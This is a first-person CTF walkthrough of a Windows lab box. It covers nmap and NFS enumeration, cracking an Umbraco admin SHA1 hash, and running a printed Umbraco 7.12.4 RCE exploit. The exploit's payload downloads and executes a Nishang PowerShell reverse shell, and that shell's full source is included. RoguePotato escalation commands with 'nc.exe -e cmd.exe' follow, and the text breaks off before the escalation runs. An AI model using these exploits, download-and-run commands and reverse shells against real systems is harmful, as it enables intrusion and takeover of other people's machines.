# Remote - Easy Box

## Nmap Scan Results

```
$ sudo nmap -p- -T4 -sVC -oA nmap/remote -vvv 10.129.230.172
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-13 17:54 EST
NSE: Loaded 157 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:54
Completed NSE at 17:54, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:54
Completed NSE at 17:54, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:54
Completed NSE at 17:54, 0.00s elapsed
Initiating Ping Scan at 17:54
Scanning 10.129.230.172 [4 ports]
Completed Ping Scan at 17:54, 0.03s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 17:54
Completed Parallel DNS resolution of 1 host. at 17:54, 0.01s elapsed
DNS resolution of 1 IPs took 0.01s. Mode: Async [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 17:54
Scanning 10.129.230.172 [65535 ports]
Discovered open port 111/tcp on 10.129.230.172
Discovered open port 135/tcp on 10.129.230.172
Discovered open port 445/tcp on 10.129.230.172
Discovered open port 139/tcp on 10.129.230.172
Discovered open port 80/tcp on 10.129.230.172
Discovered open port 21/tcp on 10.129.230.172
Discovered open port 49679/tcp on 10.129.230.172
Discovered open port 49678/tcp on 10.129.230.172
Discovered open port 49664/tcp on 10.129.230.172
Discovered open port 5985/tcp on 10.129.230.172
Discovered open port 2049/tcp on 10.129.230.172
Discovered open port 49666/tcp on 10.129.230.172
Discovered open port 49665/tcp on 10.129.230.172
Discovered open port 49667/tcp on 10.129.230.172
Discovered open port 49680/tcp on 10.129.230.172
Discovered open port 47001/tcp on 10.129.230.172
Completed SYN Stealth Scan at 17:54, 21.22s elapsed (65535 total ports)
Initiating Service scan at 17:54
Scanning 16 services on 10.129.230.172
Service scan Timing: About 56.25% done; ETC: 17:56 (0:00:37 remaining)
Completed Service scan at 17:55, 54.67s elapsed (16 services on 1 host)
NSE: Script scanning 10.129.230.172.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:55
NSE: [ftp-bounce 10.129.230.172:21] PORT response: 501 Server cannot accept argument.
Completed NSE at 17:55, 8.19s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:55
Completed NSE at 17:56, 24.39s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:56
Completed NSE at 17:56, 0.00s elapsed
Nmap scan report for 10.129.230.172
Host is up, received echo-reply ttl 127 (0.027s latency).
Scanned at 2026-11-13 17:54:22 EST for 109s
Not shown: 65519 closed tcp ports (reset)
PORT      STATE SERVICE       REASON          VERSION
21/tcp    open  ftp           syn-ack ttl 127 Microsoft ftpd
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst:
|_  SYST: Windows_NT
80/tcp    open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Home - Acme Widgets
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
111/tcp   open  rpcbind       syn-ack ttl 127 2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 127
2049/tcp  open  nlockmgr      syn-ack ttl 127 1-4 (RPC #100021)
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
47001/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49665/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49678/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49679/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49680/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 59m59s
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 2256/tcp): CLEAN (Couldn't connect)
|   Check 2 (port 15716/tcp): CLEAN (Couldn't connect)
|   Check 3 (port 24480/udp): CLEAN (Timeout)
|   Check 4 (port 47971/udp): CLEAN (Failed to receive data)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-11-13T23:55:40
|_  start_date: N/A

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 17:56
Completed NSE at 17:56, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 17:56
Completed NSE at 17:56, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 17:56
Completed NSE at 17:56, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 108.97 seconds
           Raw packets sent: 65775 (2.894MB) | Rcvd: 65545 (2.622MB)
```

Nmap revealed a lot of open ports. So, I decided to go through each of them sequentially.

## Enumerating TCP Port 21 (FTP)

The nmap scan did reveal that the `Anonymous FTP Login` is allowed. So, I went ahead & tried to do just that.

```
$ ftp 10.129.230.172
Connected to 10.129.230.172.
220 Microsoft FTP Service
Name (10.129.230.172:akku): Anonymous 
331 Anonymous access allowed, send identity (e-mail name) as password.
Password: 
230 User logged in.
Remote system type is Windows_NT.
ftp> ls
229 Entering Extended Passive Mode (|||49685|)
125 Data connection already open; Transfer starting.
226 Transfer complete.
ftp> ls -lah
229 Entering Extended Passive Mode (|||49686|)
125 Data connection already open; Transfer starting.
226 Transfer complete.
ftp>
```

Unfortunately, I didn't get anything at all in the `FTP` service & it was a dead end for me.

## Enumerating TCP Port 80 (HTTP)

Next open port that the nmap listed was `HTTP` (TCP 80). So, I decided to take a look at the web application.

![](images/image.png)

There was a lot to go through on the http port. So, I decided to enumerate this port at the very end, as the nmap has listed a lot of other open ports & it was pretty much clear that the box is a `Windows Machine` since the `SMB` service was listening on TCP port 445.

## Enumerating TCP Port 445 (SMB Service)

The next interesting port through which I could gain information was the SMB port (TCP 445). So, I decided to enumerate the SMB service next.

```
$ nxc smb 10.129.230.172
SMB         10.129.230.172  445    REMOTE           [*] Windows 10 / Server 2019 Build 17763 x64 (name:REMOTE) (domain:remote) (signing:False) (SMBv1:False)
```

Firstly, the SMB service showed that the domain name associated with the box is `REMOTE`. So, I added it to my `/etc/hosts` file.

```
$ cat /etc/hosts | grep REMOTE
10.129.230.172  REMOTE
```

Then, I continued my enumeration for the SMB service.

```
$ nxc smb 10.129.230.172 -u '' -p ''
SMB         10.129.230.172  445    REMOTE           [*] Windows 10 / Server 2019 Build 17763 x64 (name:REMOTE) (domain:remote) (signing:False) (SMBv1:False)
SMB         10.129.230.172  445    REMOTE           [-] remote\: STATUS_ACCESS_DENIED
$ nxc smb 10.129.230.172 -u '.' -p ''
SMB         10.129.230.172  445    REMOTE           [*] Windows 10 / Server 2019 Build 17763 x64 (name:REMOTE) (domain:remote) (signing:False) (SMBv1:False)
SMB         10.129.230.172  445    REMOTE           [-] remote\.: STATUS_LOGON_FAILURE
$ nxc smb 10.129.230.172 -u 'Guest' -p ''
SMB         10.129.230.172  445    REMOTE           [*] Windows 10 / Server 2019 Build 17763 x64 (name:REMOTE) (domain:remote) (signing:False) (SMBv1:False)
SMB         10.129.230.172  445    REMOTE           [-] remote\Guest: STATUS_ACCOUNT_DISABLED
```

None of the default account worked, so I couldn't perform the enumeration I wanted to on the SMB service. What's even more surprising is that even the `rid-brute` module didn't work, so I was not able to get even the users on the domain.

```
$ nxc smb 10.129.230.172 -u '' -p '' --rid-brute
SMB         10.129.230.172  445    REMOTE           [*] Windows 10 / Server 2019 Build 17763 x64 (name:REMOTE) (domain:remote) (signing:False) (SMBv1:False)
SMB         10.129.230.172  445    REMOTE           [-] remote\: STATUS_ACCESS_DENIED 
SMB         10.129.230.172  445    REMOTE           [-] Error creating DCERPC connection: Error occurs while reading from remote(104)
```

## Enumerating TCP Port 2049 (NFS)

Next convincingly useful open port that I could enumerate for potential reconnaissance on the host was TCP 2049, on which the `NFS` service runs. So, I decided to enumerate that port first.

```
$ showmount -e 10.129.230.172
Export list for 10.129.230.172:
/site_backups (everyone)
```

The `(everyone)` string means that any ip address (or anyone on the network) can mount the directory onto their machine.

```
$ sudo mkdir /mnt/remote
$ sudo mount -t nfs 10.129.230.172:site_backups /mnt/remote
$ cd /mnt/remote/
$ ls
App_Browsers  App_Plugins    bin     css           Global.asax  scripts  Umbraco_Client  Web.config
App_Data      aspnet_client  Config  default.aspx  Media        Umbraco  Views
```

Seems like the `/site_backups` directory is a backup directory for the web application. I also noted the presence of the `Umbraco` directory in the mounting point, which is a Content Management System (CMS). Which means that there must be some kind of login functionality available on the web application (for the Umbraco CMS). So, I decided to look for every config file present in the `/site_backups` directory's mounting point.

```
$ head -n 44 Web.config
<?xml version="1.0" encoding="utf-8"?>
<configuration>
[...snip...]
                <add key="umbracoConfigurationStatus" value="7.12.4" />
```

I found a potential version number of the Umbraco CMS. So, I tried to search for a public exploit associated with the version number `7.12.4` using `searchsploit`.

```
$ searchsploit Umbraco
------------------------------------------------------------------------------------------------------ ---------------------------------
 Exploit Title                                                                                        |  Path
------------------------------------------------------------------------------------------------------ ---------------------------------
Umbraco CMS - Remote Command Execution (Metasploit)                                                   | windows/webapps/19671.rb
Umbraco CMS 7.12.4 - (Authenticated) Remote Code Execution                                            | aspx/webapps/46153.py
Umbraco CMS 7.12.4 - Remote Code Execution (Authenticated)                                            | aspx/webapps/49488.py
Umbraco CMS 8.9.1 - Directory Traversal                                                               | aspx/webapps/50241.py
Umbraco CMS SeoChecker Plugin 1.9.2 - Cross-Site Scripting                                            | php/webapps/44988.txt
Umbraco v8.14.1 - 'baseUrl' SSRF                                                                      | aspx/webapps/50462.txt
------------------------------------------------------------------------------------------------------ ---------------------------------
Shellcodes: No Results
```

There was indeed a public exploit associated with the version number `7.12.4` which could potentailly provide us with `Remote Code Execution`. The only issue with that was that we would need Authentication in order to obtain `Remote Code Execution`.

So, I decided to look for potential credentials on the `/site_backups` mounting point.

```
$ ls
App_Browsers  App_Plugins    bin     css           Global.asax  scripts  Umbraco_Client  Web.config
App_Data      aspnet_client  Config  default.aspx  Media        Umbraco  Views
$ ls Umbraco
Actions              Create       endPreview.aspx  macroResultWrapper.aspx  Plugins             tree.aspx      Xslt
assets               create.aspx  Install          Masterpages              publishStatus.aspx  treeInit.aspx
ClientRedirect.aspx  Dashboard    Js               Members                  Search              umbraco.aspx
Config               Developer    lib              PartialViewMacros        Settings            Views
Controls             Dialogs      Logout.aspx      ping.aspx                Translation         Webservices
$ ls Config
404handlers.config         Dashboard.config        FileSystemProviders.config  log4net.config         trees.config
applications.config        EmbeddedMedia.config    grid.editors.config.js      metablogConfig.config  umbracoSettings.config
BackOfficeTours            ExamineIndex.config     HealthChecks.config         scripting.config
BaseRestExtensions.config  ExamineSettings.config  imageprocessor              Splashes
ClientDependency.config    feedProxy.config        Lang                        tinyMceConfig.config
$ ls Umbraco_Client
Application  Datepicker      Editors        Images          Menuicon  Preview       PunyCode       Tablesorting  Ui
CodeArea     DateTimePicker  FileUploader   MacroContainer  Modal     ProgressBar   Scrollingmenu  Tabview
ContextMenu  Dialogs         FolderBrowser  MaskedInput     Panel     Propertypane  Splitbutton    Tree
$ ls scripts
umbraco-starterkit-app.js
$ ls App_Data
cache  Logs  Models  packages  TEMP  umbraco.config  Umbraco.sdf
```

I found a yet another `umbraco.config` file under the `App_Data` directory. After listing the contents of the file, I got to know that there is an `admin` user on the web application.

```
$ head -n 30 umbraco.config
[...snip...]
<root id="-1">
  <home id="1106" key="156f1933-e327-4dce-b665-110d62720d03" parentID="-1" level="1" creatorID="0" sortOrder="0" createDate="2020-02-19T22:29:38" updateDate="2020-02-20T01:57:19" nodeName="Home" urlName="home" path="-1,1106" isDoc="" nodeType="1096" creatorName="admin" writerName="admin" writerID="0" template="1064" nodeTypeAlias="home" isPublished="true">
    <bodyText><![CDATA[{
  "name": "1 column layout",
```

Next, there was another file inside the `App_Data` directory, the `Umbraco.sdf` file, which I found out to be a database file after a quick google search.

![](images/image-1.png)

However, the content of the file was gibberish, which was expected from a database file present on a Windows Machine. So, I ran the `strings` command & grepped `admin` from it to see only the output about which I should be concerned about.

```
strings Umbraco.sdf | grep -i admin
Administratoradmindefaulten-US
Administratoradmindefaulten-USb22924d5-57de-468e-9df4-0961cf6aa30d
Administratoradminb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}en-USf8512f97-cab1-4a4b-a49f-0a2054c47a1d
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-USfeb1a998-d3bf-406a-b30b-e269d7abdf50
[...snip...]
```

I found the password hash (`b8be16afba8c314ad33d812f22a04991b90e2aaa`) for the user `admin@htb.local` in form of a `SHA1` hash. I went to [CrackStation](https://crackstation.net) to try to crack the password hash.

![](images/image-2.png)

And I was able to find a successfull crack of the hash, & the password turned out to be `baconandcheese`. I could have obtained the same with the help of hashcat as well.

## Hashcat alternative to crack the Hash

```
$ hashcat -hh | grep -i SHA1
    100 | SHA1                                                       | Raw Hash
    170 | sha1(utf16le($pass))                                       | Raw Hash
  21300 | md5($salt.sha1($salt.$pass))                               | Raw Hash salted and/or iterated
   4400 | md5(sha1($pass))                                           | Raw Hash salted and/or iterated
   [...snip...]
$ hashcat -m 100 'b8be16afba8c314ad33d812f22a04991b90e2aaa' /usr/share/wordlists/rockyou.txt
hashcat (v6.2.6) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #1: cpu-haswell-Intel(R) Core(TM) i7-14650HX, 4906/9877 MB (2048 MB allocatable), 16MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Early-Skip
* Not-Salted
* Not-Iterated
* Single-Hash
* Single-Salt
* Raw-Hash

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory required for this attack: 4 MB

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

b8be16afba8c314ad33d812f22a04991b90e2aaa:baconandcheese

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 100 (SHA1)
Hash.Target......: b8be16afba8c314ad33d812f22a04991b90e2aaa
Time.Started.....: Fri Nov 13 18:57:31 2026 (2 secs)
Time.Estimated...: Fri Nov 13 18:57:33 2026 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........: 10615.9 kH/s (0.26ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 9830400/14344385 (68.53%)
Rejected.........: 0/9830400 (0.00%)
Restore.Point....: 9814016/14344385 (68.42%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: bahooie -> babypollisteamo
Hardware.Mon.#1..: Util: 24%

Started: Fri Nov 13 18:57:24 2026
Stopped: Fri Nov 13 18:57:34 2026
```

As we can see, even hashcat was able to crack the password from the SHA1 hash. I quickly added these set of credentials that I found in `creds.txt` file on my virtual machine.

```
$ echo 'admin@htb.local:baconandcheese' > creds.txt
```

Proceeding further, now that I have the credentials, I can log into the Web Application & even the `Authenticated Remote Code Execution` was opened for me as well. I first tried to see where is the login portal for the `Umbraco CMS`, so that I can validate the credentials followed by using the `Authenticated Remote Code Execution`.

```
$ ls Umbraco
Actions              Create       endPreview.aspx  macroResultWrapper.aspx  Plugins             tree.aspx      Xslt
assets               create.aspx  Install          Masterpages              publishStatus.aspx  treeInit.aspx
ClientRedirect.aspx  Dashboard    Js               Members                  Search              umbraco.aspx
Config               Developer    lib              PartialViewMacros        Settings            Views
Controls             Dialogs      Logout.aspx      ping.aspx                Translation         Webservices
```

## Loggin in as the admin@htb.local user on Umbraco CMS

Since the `Logout.aspx` file was present inside the `Umbraco` directory, I found it safe to assume that the `Login.aspx` file would also be present inside the same directory.

![](images/image-3.png)

As soon as I hit the `http://10.129.230.172/umbraco` endpoint on my web browser, I got redirected to the login page, which was located at `http://10.129.230.172/umbraco/#/login`. Now, I tried the set of credentials I obtained from the config file enumeration, i.e., `admin@htb.local:baconandcheese`.

![](images/image-4.png)

## Exploiting the Authenticated RCE for Version number 7.12.4

And the set of credentials that I obtained worked. Now, I tried to see the contents of the public exploit for the `Authenticated RCE` to see what it does. I made a few changes to the exploit, which the exploit itself expects us to do, namely `cmd`, `proc.StartInfo.FileName`, `login`, `password` & `host`.

```
# Exploit Title: Umbraco CMS - Remote Code Execution by authenticated administrators
# Dork: N/A
# Date: 2019-01-13
# Exploit Author: Gregory DRAPERI & Hugo BOUTINON
# Vendor Homepage: http://www.umbraco.com/
# Software Link: https://our.umbraco.com/download/releases
# Version: 7.12.4
# Category: Webapps
# Tested on: Windows IIS
# CVE: N/A


import requests;

from bs4 import BeautifulSoup;

def print_dict(dico):
    print(dico.items());

print("Start");

# Execute a calc for the PoC
payload = '<?xml version="1.0"?><xsl:stylesheet version="1.0" \
xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:msxsl="urn:schemas-microsoft-com:xslt" \
xmlns:csharp_user="http://csharp.mycompany.com/mynamespace">\
<msxsl:script language="C#" implements-prefix="csharp_user">public string xml() \
{ string cmd = "IEX(IWR http://10.10.17.235/Invoke-PowerShellTcp.ps1 -UseBasicParsing)"; System.Diagnostics.Process proc = new System.Diagnostics.Process();\
 proc.StartInfo.FileName = "powershell.exe"; proc.StartInfo.Arguments = cmd;\
 proc.StartInfo.UseShellExecute = false; proc.StartInfo.RedirectStandardOutput = true; \
 proc.Start(); string output = proc.StandardOutput.ReadToEnd(); return output; } \
 </msxsl:script><xsl:template match="/"> <xsl:value-of select="csharp_user:xml()"/>\
 </xsl:template> </xsl:stylesheet> ';

login = "admin@htb.local";
password="baconandcheese";
host = "http://10.129.230.172";

# Step 1 - Get Main page
s = requests.session()
url_main =host+"/umbraco/";
r1 = s.get(url_main);
print_dict(r1.cookies);

# Step 2 - Process Login
url_login = host+"/umbraco/backoffice/UmbracoApi/Authentication/PostLogin";
loginfo = {"username":login,"password":password};
r2 = s.post(url_login,json=loginfo);

# Step 3 - Go to vulnerable web page
url_xslt = host+"/umbraco/developer/Xslt/xsltVisualize.aspx";
r3 = s.get(url_xslt);

soup = BeautifulSoup(r3.text, 'html.parser');
VIEWSTATE = soup.find(id="__VIEWSTATE")['value'];
VIEWSTATEGENERATOR = soup.find(id="__VIEWSTATEGENERATOR")['value'];
UMBXSRFTOKEN = s.cookies['UMB-XSRF-TOKEN'];
headers = {'UMB-XSRF-TOKEN':UMBXSRFTOKEN};
data = {"__EVENTTARGET":"","__EVENTARGUMENT":"","__VIEWSTATE":VIEWSTATE,"__VIEWSTATEGENERATOR":VIEWSTATEGENERATOR,"ctl00$body$xsltSelection":payload,"ctl00$body$contentPicker$ContentIdValue":"","ctl00$body$visualizeDo":"Visualize+XSLT"};

# Step 4 - Launch the attack
r4 = s.post(url_xslt,data=data,headers=headers);

print("End");

```

I used the `/usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1` in which I added a line to the end as well.

```
function Invoke-PowerShellTcp 
{ 
<#
.SYNOPSIS
Nishang script which can be used for Reverse or Bind interactive PowerShell from a target. 

.DESCRIPTION
This script is able to connect to a standard netcat listening on a port when using the -Reverse switch. 
Also, a standard netcat can connect to this script Bind to a specific port.

The script is derived from Powerfun written by Ben Turner & Dave Hardy

.PARAMETER IPAddress
The IP address to connect to when using the -Reverse switch.

.PARAMETER Port
The port to connect to when using the -Reverse switch. When using -Bind it is the port on which this script listens.

.EXAMPLE
PS > Invoke-PowerShellTcp -Reverse -IPAddress 192.168.254.226 -Port 4444

Above shows an example of an interactive PowerShell reverse connect shell. A netcat/powercat listener must be listening on 
the given IP and port. 

.EXAMPLE
PS > Invoke-PowerShellTcp -Bind -Port 4444

Above shows an example of an interactive PowerShell bind connect shell. Use a netcat/powercat to connect to this port. 

.EXAMPLE
PS > Invoke-PowerShellTcp -Reverse -IPAddress fe80::20c:29ff:fe9d:b983 -Port 4444

Above shows an example of an interactive PowerShell reverse connect shell over IPv6. A netcat/powercat listener must be
listening on the given IP and port. 

.LINK
http://www.labofapenetrationtester.com/2015/05/week-of-powershell-shells-day-1.html
https://github.com/nettitude/powershell/blob/master/powerfun.ps1
https://github.com/samratashok/nishang
#>      
    [CmdletBinding(DefaultParameterSetName="reverse")] Param(

        [Parameter(Position = 0, Mandatory = $true, ParameterSetName="reverse")]
        [Parameter(Position = 0, Mandatory = $false, ParameterSetName="bind")]
        [String]
        $IPAddress,

        [Parameter(Position = 1, Mandatory = $true, ParameterSetName="reverse")]
        [Parameter(Position = 1, Mandatory = $true, ParameterSetName="bind")]
        [Int]
        $Port,

        [Parameter(ParameterSetName="reverse")]
        [Switch]
        $Reverse,

        [Parameter(ParameterSetName="bind")]
        [Switch]
        $Bind

    )

    
    try 
    {
        #Connect back if the reverse switch is used.
        if ($Reverse)
        {
            $client = New-Object System.Net.Sockets.TCPClient($IPAddress,$Port)
        }

        #Bind to the provided port if Bind switch is used.
        if ($Bind)
        {
            $listener = [System.Net.Sockets.TcpListener]$Port
            $listener.start()    
            $client = $listener.AcceptTcpClient()
        } 

        $stream = $client.GetStream()
        [byte[]]$bytes = 0..65535|%{0}

        #Send back current username and computername
        $sendbytes = ([text.encoding]::ASCII).GetBytes("Windows PowerShell running as user " + $env:username + " on " + $env:computername + "`nCopyright (C) 2015 Microsoft Corporation. All rights reserved.`n`n")
        $stream.Write($sendbytes,0,$sendbytes.Length)

        #Show an interactive PowerShell prompt
        $sendbytes = ([text.encoding]::ASCII).GetBytes('PS ' + (Get-Location).Path + '>')
        $stream.Write($sendbytes,0,$sendbytes.Length)

        while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0)
        {
            $EncodedText = New-Object -TypeName System.Text.ASCIIEncoding
            $data = $EncodedText.GetString($bytes,0, $i)
            try
            {
                #Execute the command on the target.
                $sendback = (Invoke-Expression -Command $data 2>&1 | Out-String )
            }
            catch
            {
                Write-Warning "Something went wrong with execution of command on the target." 
                Write-Error $_
            }
            $sendback2  = $sendback + 'PS ' + (Get-Location).Path + '> '
            $x = ($error[0] | Out-String)
            $error.clear()
            $sendback2 = $sendback2 + $x

            #Return the results
            $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
            $stream.Write($sendbyte,0,$sendbyte.Length)
            $stream.Flush()  
        }
        $client.Close()
        if ($listener)
        {
            $listener.Stop()
        }
    }
    catch
    {
        Write-Warning "Something went wrong! Check if the server is reachable and you are using the correct port." 
        Write-Error $_
    }
}


Invoke-PowerShellTcp -Reverse -IPAddress 10.10.17.235 -Port 9001
```

Now that everything is set, I started a python3 http-server on port 80 on my virtual machine along with a netcat listener on port 9001 for the reverse shell callback.

```
$ sudo python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

```

```
$ rlwrap nc -lvnp 9001
Listening on 0.0.0.0 9001

```

I used `rlwrap` along with the netcat listener command so that I could use my arrow keys to go back & forth for commands. Now that everything is set up, I ran the python file. And I got a callback for the reverse shell.

```
$ rlwrap nc -lvnp 9001
Listening on 0.0.0.0 9001
Connection received on 10.129.230.172 49709
Windows PowerShell running as user REMOTE$ on REMOTE
Copyright (C) 2015 Microsoft Corporation. All rights reserved.

PS C:\windows\system32\inetsrv>whoami
iis apppool\defaultapppool
PS C:\windows\system32\inetsrv> cd c:\Users\
PS C:\Users> dir


    Directory: C:\Users


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        2/19/2020   3:12 PM                .NET v2.0
d-----        2/19/2020   3:12 PM                .NET v2.0 Classic
d-----        2/19/2020   3:12 PM                .NET v4.5
d-----        2/19/2020   3:12 PM                .NET v4.5 Classic
d-----         7/9/2021   6:50 AM                Administrator
d-----        2/19/2020   3:12 PM                Classic .NET AppPool
d-r---         1/9/2024   9:48 AM                Public


PS C:\Users> cd Public\Desktop
PS C:\Users\Public\Desktop> dir


    Directory: C:\Users\Public\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        2/20/2020   2:14 AM           1191 TeamViewer 7.lnk
-ar---       11/13/2026   6:53 PM             34 user.txt



```

And I was able to obtain the user flag as well, found at `C:\Users\Public\Desktop\user.txt`.

> NOTE: I came across the fact that the `IEX(IWR...)` method would require the `-UseBasicParsing` flag in order for this whole thing to work. Definitely worth noting & knowing why behind it all.

## Privilege Escalation

The very first thing I do on windows machine is use `whoami /priv` to see what kind of privileges do I have on the machine.

```
PS C:\Users\Public\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
PS C:\Users\Public\Desktop>
```

An interesting privilege, which was `Enabled` on the machine for the `iis apppool\defaultapppool`, was `SeImpersonatePrivilege`. `SeImpersonatePrivilege` can be exploited to impersonate a privileged account such as `NT AUTHORITY\SYSTEM` by using open source tools such as `RoguePotato` & `JuicyPotato`. I decided to use `RoguePotato` for privilege escalation.

## Using RoguePotato

`RoguePotato` is the next generation of the tool `JuicyPotato`, in which the main differentiation is that the CLSID parameter is optional However, there are still a couple of complications or should I say a couple of critical information we should take into consideration as found on [HackTricks](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.html?highlight=roguepotato#roguepotato):

1) On the attacker machine, we must listen on TCP/135 & forward to the VICTIM_IP:9999. Run the following command to do so: `socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999`
2) On victim, run `RoguePotato.exe` with local resolver (`RogueOxidResolver.exe`) on 9999 & `-r` pointing to the REDIRECTOR_IP. Run the following command to do so: `RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c nc.exe -e cmd.exe ATTACKER_IP LISTENING_PORT" -l 9999`

Taking into consideration the aforementioned points, I proceeded further doing the same. Firstly, I ran the redirector on my virtual machine (attacker machine)

```
$sudo socat tcp-listen:135,reuseaddr,fork tcp:10.129.230.172:9999
```

Next, I made sure that I have both, `RoguePotato.exe` & `RogueOxidResolver.exe` available so that I can execute the RoguePotato privilege escalation attack. Furthermore, I also made sure that I have `nc.exe` on the host, which I downloaded from [int0x33's Github](https://github.com/int0x33/nc.exe/blob/master/nc.exe).

```
PS C:\users\public\documents> dir


    Directory: C:\users\public\documents


Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
d-----       11/14/2026  12:06 AM                Windows_Server_2019_Standard                                          
-a----       11/14/2026  12:45 AM          38616 nc.exe                                                                
-a----       11/14/2026  12:39 AM         127488 RogueOxidResolver.exe                                                 
-a----       11/14/2026  12:34 AM         159232 RoguePotato.exe                                                       
-a----       11/13/2026  10:53 PM       11144192 winPEASx64.exe


```

Lastly, I made sure I was listening on TCP port 9002 to catch the reverse shell callback from the host.

```
$ nc -lvnp 9002
Listening on 0.0.0.0 9002
```

Now that I have everything in place, I proceeded with the attack.

```
